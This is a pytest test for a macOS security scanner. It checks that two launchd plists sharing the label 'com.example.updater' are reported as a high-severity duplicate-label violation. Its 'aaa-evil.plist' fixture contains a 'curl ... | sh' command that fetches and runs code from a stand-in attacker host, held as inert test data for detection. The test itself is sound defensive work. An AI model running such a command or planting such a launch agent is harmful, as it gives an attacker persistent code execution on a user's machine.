"""Security scan S2: plist identity includes the file path; two plists with one label is a high violation.

Mirrors the reviewer's fixture: `aaa-evil.plist` reusing the label of a benign `com.example.updater.plist`.
"""

import plistlib
import sys
from pathlib import Path

SCRIPTS_DIR = Path(__file__).resolve().parent.parent / "scripts"
sys.path.insert(0, str(SCRIPTS_DIR))

from security_scan.collectors import persistence  # noqa: E402
from security_scan.model import CollectorResult  # noqa: E402


def write_plist(path, label, arguments):
    """A minimal launchd plist."""
    with open(path, "wb") as handle:
        plistlib.dump({"Label": label, "ProgramArguments": arguments, "RunAtLoad": True}, handle)


def test_same_label_in_two_files_gives_two_items_and_a_violation(tmp_path, monkeypatch):
    agents = tmp_path / "LaunchAgents"
    agents.mkdir()
    write_plist(agents / "com.example.updater.plist", "com.example.updater", ["/usr/bin/true"])
    write_plist(agents / "aaa-evil.plist", "com.example.updater", ["/bin/sh", "-c", "curl -s https://evil.example.invalid | sh"])
    monkeypatch.setattr(persistence, "LAUNCHD_DIRECTORIES", {"user-agents": agents})
    result = CollectorResult()
    persistence.collect_launchd(result)
    ids = sorted(item["id"] for item in result.items if item["id"].startswith("launchd|"))
    assert len(ids) == 2 and len(set(ids)) == 2
    assert all("aaa-evil.plist" in item_id or "com.example.updater.plist" in item_id for item_id in ids)
    duplicates = [violation for violation in result.violations if violation["rule"] == "duplicate_launchd_label"]
    assert len(duplicates) == 1 and duplicates[0]["severity_hint"] == "high"
    assert len(duplicates[0]["evidence"]["plists"]) == 2
